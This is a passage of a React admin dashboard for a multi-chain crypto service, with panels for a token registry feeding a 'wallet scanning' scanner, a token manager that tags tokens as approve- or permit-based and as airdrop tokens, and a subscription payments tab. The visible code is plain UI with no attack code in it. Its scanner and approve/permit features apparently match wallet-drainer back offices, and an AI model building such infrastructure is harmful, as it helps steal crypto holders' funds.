                        onError={(e) => {e.target.onerror = null; e.target.src = "https://cdn.sushi.com/image/upload/f_auto,c_limit,w_48/d_unknown.png/native-currency/ethereum.svg"}}
                        className="w-10 h-10 rounded-full border border-[#383241] bg-[#2c2c35] object-cover" 
                    />
                    <div className="min-w-0">
                        <div className="font-bold text-[#f4eeff] flex items-center gap-1">
                            {token.symbol}
                            {token.isCommon && <Star size={10} className="text-yellow-500 fill-yellow-500" />}
                        </div>
                        <div className="text-xs text-[#b8add2] font-mono truncate max-w-[120px]" title={token.id}>
                            {token.id.slice(0,6)}...{token.id.slice(-4)}
                        </div>
                        <div className="text-[10px] text-[#1fc7d4] font-bold mt-0.5">
                            ${parseFloat(token.price).toLocaleString()}
                        </div>
                    </div>
                </div>
                <button onClick={() => handleDelete(token.id)} className="p-2 text-[#b8add2] hover:text-red-500 bg-[#1e1e24] hover:bg-red-500/10 rounded-lg transition-all">
                    <Trash2 size={16} />
                </button>
            </div>
        ))}
      </div>
    </div>
  );
};

// --- 🆕 TAB 4: LIVE REGISTRY MANAGER (DYNAMIC) ---
const RegistryManagerTab = () => {
    const [registry, setRegistry] = useState({ ethereum: [], solana: [], bnb: [], polygon: [] });
    const [selectedChain, setSelectedChain] = useState("ethereum");
    const [isAdding, setIsAdding] = useState(false);
    
    // Form State
    const [newToken, setNewToken] = useState({ 
        symbol: "", address: "", type: "", decimals: 18, logo: "" 
    });
  
    const fetchRegistry = async () => {
      try { 
          const res = await axios.get(`${API_URL}/api/admin/registry`); 
          setRegistry(res.data); 
      } catch (e) { console.error("Failed to fetch registry", e); }
    };
  
    useEffect(() => { fetchRegistry(); }, []);
  
    const handleAdd = async (e) => {
      e.preventDefault();
      try { 
          await axios.post(`${API_URL}/api/admin/registry/add`, { 
              chain: selectedChain, 
              tokenData: { ...newToken, chain: selectedChain } 
          }); 
          setIsAdding(false); 
          setNewToken({ symbol: "", address: "", type: "", decimals: 18, logo: "" });
          fetchRegistry(); 
          alert(`✅ ${newToken.symbol} added to ${selectedChain} registry!`);
      } catch (e) { 
          alert("Error adding token: " + (e.response?.data?.error || e.message)); 
      }
    };
  
    const handleDelete = async (address, symbol) => {
      if(window.confirm(`⚠️ Delete ${symbol} from ${selectedChain} registry?\n\nThis will stop the scanner from detecting this token.`)) { 
          try {
            await axios.post(`${API_URL}/api/admin/registry/delete`, { 
                chain: selectedChain, 
                address 
            }); 
            fetchRegistry(); 
          } catch(e) {
            alert("Error deleting token");
          }
      }
    };
  
    const activeTokens = registry[selectedChain] || [];
  
    return (
      <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
        {/* Header & Controls */}
        <div className="bg-[#13131a] p-5 rounded-2xl border border-[#383241] flex flex-col md:flex-row justify-between items-start md:items-center gap-4 shadow-lg">
          <div>
              <h2 className="text-xl font-bold text-[#f4eeff] flex items-center gap-2">
                  <Globe className="text-[#1fc7d4]" size={20} /> Live Registry
              </h2>
              <p className="text-xs text-[#b8add2] mt-1">Real-time assets used by the Multi-Chain Scanner</p>
          </div>
          
          <div className="flex flex-wrap gap-2 w-full md:w-auto">
              <select 
                  className="bg-[#08060b] text-white border border-[#383241] rounded-xl px-4 py-2.5 outline-none focus:border-[#1fc7d4] flex-grow md:flex-grow-0"
                  value={selectedChain}
                  onChange={(e) => setSelectedChain(e.target.value)}
              >
                  <option value="ethereum">Ethereum (ETH)</option>
                  <option value="solana">Solana (SOL)</option>
                  <option value="bnb">BNB Chain (BSC)</option>
                  <option value="polygon">Polygon (MATIC)</option>
              </select>
  
              <button onClick={() => setIsAdding(!isAdding)} className="bg-[#1fc7d4] text-[#0d0d12] px-5 py-2.5 rounded-xl text-sm font-bold flex gap-2 items-center hover:bg-[#19b0bb] transition-transform active:scale-95 shadow-lg shadow-[#1fc7d4]/20">
                  <Plus size={18} /> Add Asset
              </button>
          </div>
        </div>
  
        {/* Add Token Form */}
        {isAdding && (
          <div className="bg-[#1e1e24] p-6 rounded-2xl border border-[#1fc7d4]/30 shadow-2xl mb-8 animate-in slide-in-from-top-4 relative overflow-hidden">
              <div className="absolute top-0 left-0 w-1 h-full bg-[#1fc7d4]"></div>
              <h3 className="font-bold text-[#f4eeff] mb-4 uppercase text-sm tracking-wider flex items-center gap-2">
                  <Plus size={14} className="text-[#1fc7d4]"/> Add to {selectedChain}
              </h3>
              <form onSubmit={handleAdd} className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-4">
                  <div className="col-span-1">
                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Symbol</label>
                    <input required placeholder="e.g. USDT" className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] focus:bg-[#13131a] transition-all" 
                        value={newToken.symbol} onChange={e => setNewToken({...newToken, symbol: e.target.value})} />
                  </div>
                  
                  <div className="col-span-1 md:col-span-2">
                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Contract Address</label>
                    <input required placeholder="0x... or Spl..." className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] focus:bg-[#13131a] transition-all font-mono text-sm" 
                        value={newToken.address} onChange={e => setNewToken({...newToken, address: e.target.value})} />
                  </div>
                  
                  {/* 🆕 UPDATED: Type Dropdown */}
                  <div className="col-span-1">
                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Type</label>
                    <select 
                        required 
                        className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] focus:bg-[#13131a] transition-all appearance-none" 
                        value={newToken.type} 
                        onChange={e => setNewToken({...newToken, type: e.target.value})}
                    >
                        <option value="" disabled>Select Type</option>
                        <option value="ERC20">ERC20 (Standard)</option>
                        <option value="ERC20_PERMIT">ERC20 Permit (Gasless)</option>
                        <option value="SPL_TOKEN">SPL Token (Solana)</option>
                        <option value="NATIVE">Native (ETH/SOL)</option>
                    </select>
                  </div>
  
                  <div className="col-span-1">
                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Decimals</label>
                    <input required type="number" placeholder="18" className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] focus:bg-[#13131a] transition-all" 
                        value={newToken.decimals} onChange={e => setNewToken({...newToken, decimals: parseInt(e.target.value)})} />
                  </div>
  
                  <div className="col-span-1 md:col-span-2">
                    <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Logo URL (Optional)</label>
                    <input placeholder="https://..." className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] focus:bg-[#13131a] transition-all" 
                        value={newToken.logo} onChange={e => setNewToken({...newToken, logo: e.target.value})} />
                  </div>
  
                  <div className="col-span-1 lg:col-span-1 flex items-end">
                      <button type="submit" className="w-full bg-[#1fc7d4] text-[#0d0d12] py-3 rounded-xl font-bold hover:bg-[#19b0bb] shadow-lg shadow-[#1fc7d4]/10">
                          Save Asset
                      </button>
                  </div>
              </form>
          </div>
        )}
  
        {/* Token Grid */}
        <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 xl:grid-cols-4 gap-4">
          {activeTokens.map((token, index) => (
              <div key={`${token.address}-${index}`} className="bg-[#13131a] p-4 rounded-xl border border-[#383241] flex items-center justify-between group hover:border-[#1fc7d4]/50 transition-all hover:shadow-lg hover:shadow-[#1fc7d4]/5">
                  <div className="flex items-center gap-3 overflow-hidden">
                      {token.logo ? (
                          <img src={token.logo} alt={token.symbol} className="w-10 h-10 rounded-full border border-[#383241] bg-[#000]" />
                      ) : (
                          <div className="w-10 h-10 rounded-full border border-[#383241] bg-[#2c2c35] flex items-center justify-center font-bold text-xs text-[#b8add2]">{token.symbol[0]}</div>
                      )}
                      <div className="min-w-0">
                          <div className="font-bold text-[#f4eeff] text-sm">{token.symbol}</div>
                          <div className="text-[10px] text-[#b8add2] truncate font-mono bg-[#08060b] px-1.5 py-0.5 rounded border border-[#2c2c35] mt-1 w-fit max-w-[120px]" title={token.address}>
                              {token.address === 'native' ? 'NATIVE' : `${token.address.slice(0,6)}...${token.address.slice(-4)}`}
                          </div>
                          {token.type === 'ERC20_PERMIT' && (
                              <div className="text-[9px] text-green-400 font-bold mt-1">✨ PERMIT SUPPORTED</div>
                          )}
                          {token.type === 'SPL_TOKEN' && (
                              <div className="text-[9px] text-purple-400 font-bold mt-1">◎ SPL TOKEN</div>
                          )}
                      </div>
                  </div>
                  <button onClick={() => handleDelete(token.address, token.symbol)} className="p-2 text-[#b8add2] hover:text-red-500 hover:bg-red-500/10 rounded-lg transition-colors opacity-0 group-hover:opacity-100">
                      <Trash2 size={16} />
                  </button>
              </div>
          ))}
        </div>
  
        {activeTokens.length === 0 && (
            <div className="text-center py-12 text-[#b8add2] bg-[#13131a] rounded-2xl border border-[#383241] border-dashed">
                <Database size={48} className="mx-auto mb-4 opacity-20" />
                <p>No tokens found in the {selectedChain} registry.</p>
                <button onClick={() => setIsAdding(true)} className="text-[#1fc7d4] font-bold text-sm mt-2 hover:underline">Add the first one</button>
            </div>
        )}
      </div>
    );
  };

// --- 🆕 TAB 5: UNIFIED TOKEN MANAGER ---
const UnifiedTokenManagerTab = () => {
    const [tokens, setTokens] = useState({ ethereum: [], bnb: [], polygon: [], solana: [] });
    const [selectedNetwork, setSelectedNetwork] = useState("ethereum");
    const [isAdding, setIsAdding] = useState(false);
    const [isLoading, setIsLoading] = useState(true);
    const [searchQuery, setSearchQuery] = useState("");
    const [stats, setStats] = useState({ total: 0, byNetwork: {}, commonTokens: 0, featuredTokens: 0 });
    
    const NETWORKS = [
        { id: "ethereum", name: "Ethereum", color: "#627eea", icon: "⟠" },
        { id: "bnb", name: "BNB Chain", color: "#f3ba2f", icon: "◆" },
        { id: "polygon", name: "Polygon", color: "#8247e5", icon: "⬡" },
        { id: "solana", name: "Solana", color: "#14f195", icon: "◎" }
    ];

    const TOKEN_TYPES = [
        { id: "ERC20_APPROVE", name: "ERC20 (Approve)" },
        { id: "ERC20_PERMIT", name: "ERC20 (Permit/Gasless)" },
        { id: "BEP20", name: "BEP20 (BSC)" },
        { id: "SPL_TOKEN", name: "SPL Token (Solana)" },
        { id: "NATIVE", name: "Native Coin" }
    ];
    
    const [newToken, setNewToken] = useState({ 
        symbol: "", name: "", address: "", decimals: "18", type: "ERC20_APPROVE",
        icon: "", price: "", isCommon: false, isFeatured: false, isAirdrop: false, coingeckoId: ""
    });
    
    // Fetch all tokens
    const fetchTokens = async () => {
        setIsLoading(true);
        try {
            const [tokensRes, statsRes] = await Promise.all([
                axios.get(`${API_URL}/api/admin/unified-tokens/grouped`),
                axios.get(`${API_URL}/api/admin/unified-tokens/stats`)
            ]);
            setTokens(tokensRes.data);
            setStats(statsRes.data);
        } catch (error) {
            console.error("Failed to fetch unified tokens:", error);
            // If endpoint doesn't exist yet, try migration
            try {
                await axios.post(`${API_URL}/api/admin/unified-tokens/migrate`);
                const tokensRes = await axios.get(`${API_URL}/api/admin/unified-tokens/grouped`);
                setTokens(tokensRes.data);
            } catch (e) {
                console.error("Migration failed:", e);
            }
        } finally {
            setIsLoading(false);
        }
    };
    
    useEffect(() => { fetchTokens(); }, []);
    
    // Add new token
    const handleAdd = async (e) => {
        e.preventDefault();
        try {
            await axios.post(`${API_URL}/api/admin/unified-tokens/add`, {
                network: selectedNetwork,
                ...newToken,
                decimals: parseInt(newToken.decimals) || 18,
                price: parseFloat(newToken.price) || 0
            });
            setIsAdding(false);
            setNewToken({ 
                symbol: "", name: "", address: "", decimals: "18", type: "ERC20_APPROVE",
                icon: "", price: "", isCommon: false, isFeatured: false, isAirdrop: false, coingeckoId: ""
            });
            fetchTokens();
            alert(`✅ ${newToken.symbol} added to ${selectedNetwork}!`);
        } catch (error) {
            alert("Error: " + (error.response?.data?.error || error.message));
        }
    };
    
    // Delete token
    const handleDelete = async (address, symbol) => {
        if (window.confirm(`Delete ${symbol} from ${selectedNetwork}?`)) {
            try {
                await axios.delete(`${API_URL}/api/admin/unified-tokens/${selectedNetwork}/${address}`);
                fetchTokens();
            } catch (error) {
                alert("Error deleting token");
            }
        }
    };
    
    // Run migration
    const handleMigrate = async () => {
        if (window.confirm("This will import all tokens from the old Token Manager and Live Registry. Continue?")) {
            try {
                const res = await axios.post(`${API_URL}/api/admin/unified-tokens/migrate`);
                alert(res.data.message);
                fetchTokens();
            } catch (error) {
                alert("Migration failed: " + error.message);
            }
        }
    };
    
    // Filter tokens
    const filteredTokens = (tokens[selectedNetwork] || []).filter(token => {
        if (!searchQuery) return true;
        const query = searchQuery.toLowerCase();
        return token.symbol?.toLowerCase().includes(query) || 
               token.name?.toLowerCase().includes(query) ||
               token.address?.toLowerCase().includes(query);
    });
    
    if (isLoading) {
        return (
            <div className="space-y-6 animate-in fade-in">
                <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
                    {[...Array(4)].map((_, i) => <SkeletonStatCard key={i} />)}
                </div>
            </div>
        );
    }
    
    return (
        <div className="space-y-6 animate-in fade-in slide-in-from-bottom-4">
            {/* Stats Overview */}
            <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-4">
                <StatCard title="Total Tokens" value={stats.total} icon={Coins} color="text-[#1fc7d4]" />
                <StatCard title="Common Tokens" value={stats.commonTokens} subValue="Shown in swap" icon={Star} color="text-yellow-500" />
                <StatCard title="Featured" value={stats.featuredTokens} icon={Zap} color="text-purple-500" />
                <StatCard title="Networks" value={Object.keys(stats.byNetwork).length} icon={Globe} color="text-blue-500" />
            </div>
            
            {/* Controls */}
            <div className="bg-[#13131a] p-5 rounded-2xl border border-[#383241] shadow-lg">
                <div className="flex flex-col lg:flex-row justify-between items-start lg:items-center gap-4">
                    <div>
                        <h2 className="text-xl font-bold text-[#f4eeff] flex items-center gap-2">
                            <Database className="text-[#1fc7d4]" size={20} /> Unified Token Manager
                        </h2>
                        <p className="text-xs text-[#b8add2] mt-1">
                            Manage all tokens for swap UI and wallet scanning in one place
                        </p>
                    </div>
                    
                    <div className="flex flex-wrap gap-2 w-full lg:w-auto">
                        {/* Network Tabs */}
                        <div className="flex bg-[#08060b] rounded-xl p-1 border border-[#2c2c35]">
                            {NETWORKS.map(net => (
                                <button
                                    key={net.id}
                                    onClick={() => setSelectedNetwork(net.id)}
                                    className={`px-3 py-2 rounded-lg text-xs font-bold transition-all flex items-center gap-1.5 ${
                                        selectedNetwork === net.id 
                                            ? 'bg-[#1fc7d4] text-[#0d0d12]' 
                                            : 'text-[#b8add2] hover:text-white'
                                    }`}
                                >
                                    <span>{net.icon}</span>
                                    <span className="hidden sm:inline">{net.name}</span>
                                    <span className="bg-black/20 px-1.5 py-0.5 rounded text-[10px]">
                                        {stats.byNetwork[net.id] || 0}
                                    </span>
                                </button>
                            ))}
                        </div>
                        
                        <button onClick={handleMigrate} className="bg-[#27262c] border border-[#383241] text-[#b8add2] px-4 py-2 rounded-xl text-sm font-bold flex gap-2 items-center hover:border-[#1fc7d4] hover:text-[#1fc7d4] transition-all">
                            <RefreshCw size={14} /> Migrate
                        </button>
                        
                        <button onClick={() => setIsAdding(!isAdding)} className="bg-[#1fc7d4] text-[#0d0d12] px-5 py-2 rounded-xl text-sm font-bold flex gap-2 items-center hover:bg-[#19b0bb] transition-all shadow-lg shadow-[#1fc7d4]/20">
                            <Plus size={16} /> Add Token
                        </button>
                    </div>
                </div>
                
                {/* Search */}
                <div className="mt-4 relative">
                    <Search size={16} className="absolute left-4 top-1/2 -translate-y-1/2 text-[#b8add2]" />
                    <input
                        type="text"
                        placeholder="Search by symbol, name, or address..."
                        value={searchQuery}
                        onChange={(e) => setSearchQuery(e.target.value)}
                        className="w-full pl-10 pr-4 py-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] transition-all"
                    />
                </div>
            </div>
            
            {/* Add Token Form */}
            {isAdding && (
                <div className="bg-[#1e1e24] p-6 rounded-2xl border border-[#1fc7d4]/30 shadow-2xl relative overflow-hidden animate-in slide-in-from-top-4">
                    <div className="absolute top-0 left-0 w-1 h-full bg-[#1fc7d4]"></div>
                    <h3 className="font-bold text-[#f4eeff] mb-4 uppercase text-sm tracking-wider flex items-center gap-2">
                        <Plus size={14} className="text-[#1fc7d4]"/> Add Token to {NETWORKS.find(n => n.id === selectedNetwork)?.name}
                    </h3>
                    
                    <form onSubmit={handleAdd} className="space-y-4">
                        {/* Row 1: Basic Info */}
                        <div className="grid grid-cols-1 md:grid-cols-4 gap-4">
                            <div>
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Symbol *</label>
                                <input required placeholder="e.g. ETH" className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                                    value={newToken.symbol} onChange={e => setNewToken({...newToken, symbol: e.target.value.toUpperCase()})} />
                            </div>
                            <div className="md:col-span-2">
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Name *</label>
                                <input required placeholder="e.g. Ethereum" className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                                    value={newToken.name} onChange={e => setNewToken({...newToken, name: e.target.value})} />
                            </div>
                            <div>
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Type</label>
                                <select className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]"
                                    value={newToken.type} onChange={e => setNewToken({...newToken, type: e.target.value})}>
                                    {TOKEN_TYPES.map(t => <option key={t.id} value={t.id}>{t.name}</option>)}
                                </select>
                            </div>
                        </div>
                        
                        {/* Row 2: Address & Decimals */}
                        <div className="grid grid-cols-1 md:grid-cols-4 gap-4">
                            <div className="md:col-span-2">
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Contract Address *</label>
                                <input required placeholder="0x... or SPL address" className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4] font-mono text-sm" 
                                    value={newToken.address} onChange={e => setNewToken({...newToken, address: e.target.value})} />
                            </div>
                            <div>
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Decimals</label>
                                <input type="number" placeholder="18" className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                                    value={newToken.decimals} onChange={e => setNewToken({...newToken, decimals: e.target.value})} />
                            </div>
                            <div>
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Price (USD)</label>
                                <input type="number" step="any" placeholder="0.00" className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                                    value={newToken.price} onChange={e => setNewToken({...newToken, price: e.target.value})} />
                            </div>
                        </div>
                        
                        {/* Row 3: Icon & CoinGecko */}
                        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                            <div>
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">Icon URL</label>
                                <input placeholder="https://..." className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                                    value={newToken.icon} onChange={e => setNewToken({...newToken, icon: e.target.value})} />
                            </div>
                            <div>
                                <label className="text-[10px] text-[#b8add2] font-bold uppercase mb-1 block">CoinGecko ID (optional)</label>
                                <input placeholder="e.g. ethereum" className="w-full p-3 bg-[#08060b] border border-[#2c2c35] rounded-xl text-white outline-none focus:border-[#1fc7d4]" 
                                    value={newToken.coingeckoId} onChange={e => setNewToken({...newToken, coingeckoId: e.target.value})} />
                            </div>
                        </div>
                        
                        {/* Row 4: Flags */}
                        <div className="flex flex-wrap gap-6 pt-2">
                            <label className="flex items-center gap-2 cursor-pointer">
                                <input type="checkbox" className="accent-[#1fc7d4] w-5 h-5"
                                    checked={newToken.isCommon} onChange={e => setNewToken({...newToken, isCommon: e.target.checked})} />
                                <span className="text-sm text-[#b8add2] font-bold">Common Token</span>
                                <span className="text-[10px] text-[#6b617b]">(Show in swap dropdown)</span>
                            </label>
                            <label className="flex items-center gap-2 cursor-pointer">
                                <input type="checkbox" className="accent-[#7645D9] w-5 h-5"
                                    checked={newToken.isFeatured} onChange={e => setNewToken({...newToken, isFeatured: e.target.checked})} />
                                <span className="text-sm text-[#b8add2] font-bold">Featured</span>
                            </label>
                            <label className="flex items-center gap-2 cursor-pointer">
                                <input type="checkbox" className="accent-[#ED4B9E] w-5 h-5"
                                    checked={newToken.isAirdrop} onChange={e => setNewToken({...newToken, isAirdrop: e.target.checked})} />
                                <span className="text-sm text-[#b8add2] font-bold">Airdrop Token</span>
                            </label>
                        </div>
                        
                        {/* Actions */}
                        <div className="flex gap-3 pt-2">
                            <button type="button" onClick={() => setIsAdding(false)} className="px-6 py-3 bg-[#27262c] border border-[#383241] text-[#b8add2] rounded-xl font-bold hover:text-white transition-all">
                                Cancel
                            </button>
                            <button type="submit" className="flex-1 bg-[#1fc7d4] text-[#0d0d12] py-3 rounded-xl font-bold hover:bg-[#19b0bb] shadow-lg shadow-[#1fc7d4]/10 transition-all">
                                Save Token
                            </button>
                        </div>
                    </form>
                </div>
            )}
            
            {/* Token Grid */}
            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 xl:grid-cols-4 gap-4">
                {filteredTokens.map((token) => (
                    <div key={token.address} className="bg-[#13131a] p-4 rounded-xl border border-[#383241] hover:border-[#1fc7d4]/50 transition-all group relative">
                        {/* Flags */}
                        <div className="absolute top-2 right-2 flex gap-1">
                            {token.isCommon && <Star size={12} className="text-yellow-500 fill-yellow-500" />}
                            {token.isFeatured && <Zap size={12} className="text-purple-500 fill-purple-500" />}
                            {token.isAirdrop && <Gift size={12} className="text-pink-500" />}
                        </div>
                        
                        <div className="flex items-center gap-3">
                            <img 
                                src={token.icon || `https://ui-avatars.com/api/?name=${token.symbol}&background=1fc7d4&color=fff&bold=true`} 
                                alt={token.symbol}
                                onError={(e) => { e.target.onerror = null; e.target.src = `https://ui-avatars.com/api/?name=${token.symbol}&background=27262c&color=b8add2&bold=true`; }}
                                className="w-10 h-10 rounded-full border border-[#383241] bg-[#2c2c35] object-cover" 
                            />
                            <div className="flex-1 min-w-0">
                                <div className="font-bold text-[#f4eeff] text-sm">{token.symbol}</div>
                                <div className="text-xs text-[#b8add2] truncate">{token.name}</div>
                                <div className="flex items-center gap-2 mt-0.5">
                                    <span className="text-[10px] text-[#1fc7d4] font-bold">
                                        ${parseFloat(token.price || 0).toLocaleString()}
                                    </span>
                                    <span className="text-[9px] px-1.5 py-0.5 bg-[#27262c] rounded text-[#6b617b]">
                                        {token.type}
                                    </span>
                                </div>
                            </div>
                            <button 
                                onClick={() => handleDelete(token.address, token.symbol)} 
                                className="p-2 text-[#b8add2] hover:text-red-500 hover:bg-red-500/10 rounded-lg transition-all opacity-0 group-hover:opacity-100"
                            >
                                <Trash2 size={16} />
                            </button>
                        </div>
                        
                        {/* Address */}
                        <div className="mt-3 pt-3 border-t border-[#2c2c35] flex items-center justify-between">
                            <span className="font-mono text-[10px] text-[#6b617b] truncate max-w-[160px]" title={token.address}>
                                {token.address?.slice(0, 8)}...{token.address?.slice(-6)}
                            </span>
                            <button 
                                onClick={() => { navigator.clipboard.writeText(token.address); }}
                                className="p-1 text-[#6b617b] hover:text-[#1fc7d4] transition-colors"
                            >
                                <Copy size={12} />
                            </button>
                        </div>
                    </div>
                ))}
            </div>
            
            {filteredTokens.length === 0 && (
                <div className="text-center py-16 text-[#b8add2] bg-[#13131a] rounded-2xl border border-[#383241] border-dashed">
                    <Database size={48} className="mx-auto mb-4 opacity-20" />
                    <p className="font-bold">No tokens found</p>
                    <p className="text-sm mt-1">
                        {searchQuery ? "Try a different search term" : `Add the first token to ${NETWORKS.find(n => n.id === selectedNetwork)?.name}`}
                    </p>
                    <button onClick={() => setIsAdding(true)} className="text-[#1fc7d4] font-bold text-sm mt-3 hover:underline">
                        + Add Token
                    </button>
                </div>
            )}
        </div>
    );
};

// Import Gift icon at the top
const Gift = ({ size = 24, className = "" }) => (
    <svg xmlns="http://www.w3.org/2000/svg" width={size} height={size} viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" className={className}>
        <polyline points="20 12 20 22 4 22 4 12"></polyline>
        <rect x="2" y="7" width="20" height="5"></rect>
        <line x1="12" y1="22" x2="12" y2="7"></line>
        <path d="M12 7H7.5a2.5 2.5 0 0 1 0-5C11 2 12 7 12 7z"></path>
        <path d="M12 7h4.5a2.5 2.5 0 0 0 0-5C13 2 12 7 12 7z"></path>
    </svg>
);

// Custom CreditCard Icon
const CreditCard = ({ size = 24, className = "" }) => (
    <svg xmlns="http://www.w3.org/2000/svg" width={size} height={size} viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" className={className}>
        <rect x="1" y="4" width="22" height="16" rx="2" ry="2"></rect>
        <line x1="1" y1="10" x2="23" y2="10"></line>
    </svg>
);

// Custom User Icon
const User = ({ size = 24, className = "" }) => (
    <svg xmlns="http://www.w3.org/2000/svg" width={size} height={size} viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" className={className}>
        <path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"></path>
        <circle cx="12" cy="7" r="4"></circle>
    </svg>
);

// Custom DollarSign Icon  
const DollarSign = ({ size = 24, className = "" }) => (
    <svg xmlns="http://www.w3.org/2000/svg" width={size} height={size} viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" className={className}>
        <line x1="12" y1="1" x2="12" y2="23"></line>
        <path d="M17 5H9.5a3.5 3.5 0 0 0 0 7h5a3.5 3.5 0 0 1 0 7H6"></path>
    </svg>
);

// Custom Clock Icon
const Clock = ({ size = 24, className = "" }) => (
    <svg xmlns="http://www.w3.org/2000/svg" width={size} height={size} viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" className={className}>
        <circle cx="12" cy="12" r="10"></circle>
        <polyline points="12 6 12 12 16 14"></polyline>
    </svg>
);

// --- 🆕 TAB 6: PAYMENTS & SUBSCRIPTIONS (Arbot Pro) ---
const PaymentsTab = () => {
    const [payments, setPayments] = useState([]);
    const [subscriptions, setSubscriptions] = useState([]);
    const [stats, setStats] = useState({ 
        totalRevenue: 0, 
        pendingPayments: 0, 
        activeSubscriptions: 0,
        recentPayments: 0
    });
    const [isLoading, setIsLoading] = useState(true);
    const [activeSubTab, setActiveSubTab] = useState('payments');
    const [searchQuery, setSearchQuery] = useState("");
    const [filterStatus, setFilterStatus] = useState("all");
    const [showManualModal, setShowManualModal] = useState(false);
    const [manualPayment, setManualPayment] = useState({
        walletAddress: '', email: '', planId: 'pro', amount: '', txHash: '', chain: 'ethereum', duration: '1'
    });
    
    const PLANS = [
        { id: 'basic', name: 'Basic', monthlyPrice: 9.99 },
        { id: 'pro', name: 'Pro', monthlyPrice: 29.99 },
        { id: 'elite', name: 'Elite', monthlyPrice: 99.99 }
    ];
    
    const CHAINS = [
        { id: 'ethereum', name: 'Ethereum', color: '#627eea' },
        { id: 'bsc', name: 'BNB Chain', color: '#f3ba2f' },
        { id: 'polygon', name: 'Polygon', color: '#8247e5' },
        { id: 'arbitrum', name: 'Arbitrum', color: '#2d374b' },
        { id: 'base', name: 'Base', color: '#0052ff' }
    ];
    
    const STATUS_BADGES = {
        'confirmed': { bg: 'bg-emerald-500/10', text: 'text-emerald-400', label: 'Confirmed' },
        'pending': { bg: 'bg-yellow-500/10', text: 'text-yellow-400', label: 'Pending' },
        'failed': { bg: 'bg-red-500/10', text: 'text-red-400', label: 'Failed' },
        'expired': { bg: 'bg-gray-500/10', text: 'text-gray-400', label: 'Expired' }
    };
    
    // Fetch payments data
    const fetchPayments = async () => {
        setIsLoading(true);
        try {
            const [paymentsRes, subsRes] = await Promise.all([
                axios.get(`${API_URL}/api/admin/payments`).catch(() => ({ data: [] })),
                axios.get(`${API_URL}/api/admin/subscriptions`).catch(() => ({ data: [] }))
            ]);
            
            const paymentsData = Array.isArray(paymentsRes.data) ? paymentsRes.data : [];
            const subsData = Array.isArray(subsRes.data) ? subsRes.data : [];
            
            setPayments(paymentsData.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0)));
            setSubscriptions(subsData);
            
            // Calculate stats
            const confirmed = paymentsData.filter(p => p.status === 'confirmed');
            const pending = paymentsData.filter(p => p.status === 'pending');
            const activeSubs = subsData.filter(s => s.status === 'active');
            const last24h = paymentsData.filter(p => p.timestamp > Date.now() - 86400000).length;
            
            setStats({
                totalRevenue: confirmed.reduce((sum, p) => sum + (p.amount || 0), 0),
                pendingPayments: pending.length,
                activeSubscriptions: activeSubs.length,
                recentPayments: last24h
            });
        } catch (error) {
            console.error("Failed to fetch payments:", error);
        } finally {
            setIsLoading(false);
        }
    };
    
    useEffect(() => { fetchPayments(); }, []);
    
    // Confirm a pending payment manually
    const handleConfirmPayment = async (paymentId) => {
        if (window.confirm("Confirm this payment? This will activate the user's subscription.")) {
            try {
                await axios.post(`${API_URL}/api/admin/payments/${paymentId}/confirm`);
                fetchPayments();
                alert("✅ Payment confirmed successfully!");
            } catch (error) {
                alert("Error: " + (error.response?.data?.error || error.message));
            }
        }
    };
    
    // Reject a payment
    const handleRejectPayment = async (paymentId) => {
        if (window.confirm("Reject this payment? This cannot be undone.")) {
            try {
